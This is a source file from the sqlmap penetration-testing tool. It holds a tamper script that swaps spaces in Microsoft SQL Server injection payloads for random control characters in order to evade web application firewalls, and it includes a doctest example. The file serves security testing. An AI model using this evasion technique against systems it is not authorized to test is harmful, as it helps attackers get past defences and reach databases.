#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import os
import random

from lib.core.common import singleTimeWarnMessage
from lib.core.common import splitOriginalValue
from lib.core.compat import xrange
from lib.core.enums import DBMS
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.LOW

def dependencies():
    singleTimeWarnMessage("tamper script '%s' is only meant to be run against %s" % (os.path.basename(__file__).split(".")[0], DBMS.MSSQL))

def tamper(payload, **kwargs):
    """
    Replaces (MsSQL) instances of space character (' ') with a random blank character from a valid set of alternate characters

    Requirement:
        * Microsoft SQL Server

    Tested against:
        * Microsoft SQL Server 2000
        * Microsoft SQL Server 2005

    Notes:
        * Useful to bypass several web application firewalls

    >>> random.seed(0)
    >>> tamper('SELECT id FROM users')
    'SELECT%0Did%0DFROM%04users'
    """

    prefix, payload = splitOriginalValue(payload)
    if prefix:
        return prefix + tamper(payload, **kwargs)

    # ASCII table:
    #   SOH     01      start of heading
    #   STX     02      start of text
    #   ETX     03      end of text
    #   EOT     04      end of transmission
    #   ENQ     05      enquiry
    #   ACK     06      acknowledge
    #   BEL     07      bell
    #   BS      08      backspace
    #   TAB     09      horizontal tab
    #   LF      0A      new line
    #   VT      0B      vertical TAB
    #   FF      0C      new page
    #   CR      0D      carriage return
    #   SO      0E      shift out
    #   SI      0F      shift in
    blanks = ('%01', '%02', '%03', '%04', '%05', '%06', '%07', '%08', '%09', '%0B', '%0C', '%0D', '%0E', '%0F', '%0A')
    retVal = payload

    if payload:
        retVal = ""
        quote, doublequote, firstspace = False, None, False

        for i in xrange(len(payload)):
            if not (quote or doublequote) and (payload[i] == '#' or payload[i:i + 3] == '-- '):
                blanks = [_ for _ in blanks if _ not in ("%0A", "%0D")]      # Note: new line would prematurely end the comment

            if not firstspace:
                if payload[i].isspace():
                    firstspace = True
                    retVal += random.choice(blanks)
                    continue

            elif payload[i] == '\'' and not doublequote and (i == 0 or payload[i - 1] != '\\'):
                quote = not quote

            elif payload[i] in (doublequote or "\"`[") and not quote and (i == 0 or payload[i - 1] != '\\'):
                doublequote = None if doublequote else payload[i].replace('[', ']')

            elif payload[i] == " " and not doublequote and not quote:
                retVal += random.choice(blanks)
                continue

            retVal += payload[i]

    return retVal
